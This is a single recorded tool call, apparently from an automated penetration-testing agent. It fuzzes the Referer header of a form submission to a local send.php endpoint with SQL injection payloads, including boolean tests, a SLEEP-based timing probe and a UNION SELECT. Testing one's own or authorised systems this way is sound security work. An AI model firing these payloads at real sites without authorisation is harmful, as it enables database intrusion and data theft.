# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"content-type":"application/x-www-form-urlencoded","form":{"email":"e@t.com","fullname":"a","phone":"1","subject":"s"},"fuzztag":true,"headers":{"Referer":"{{params(p)}}"},"max-body-size":60,"max-requests":6,"method":"POST","redirect-times":0,"timeout":25,"url":"http://127.0.0.1:33084/send.php","variables":{"p":["http://x/","http://x/'","http://x/' AND '1'='1","http://x/' AND '1'='2","http://x/' AND SLEEP(3)-- -","http://x/' UNION SELECT 1,2,3,4-- -"]}},"identifier":"probe_referer_header"}
```

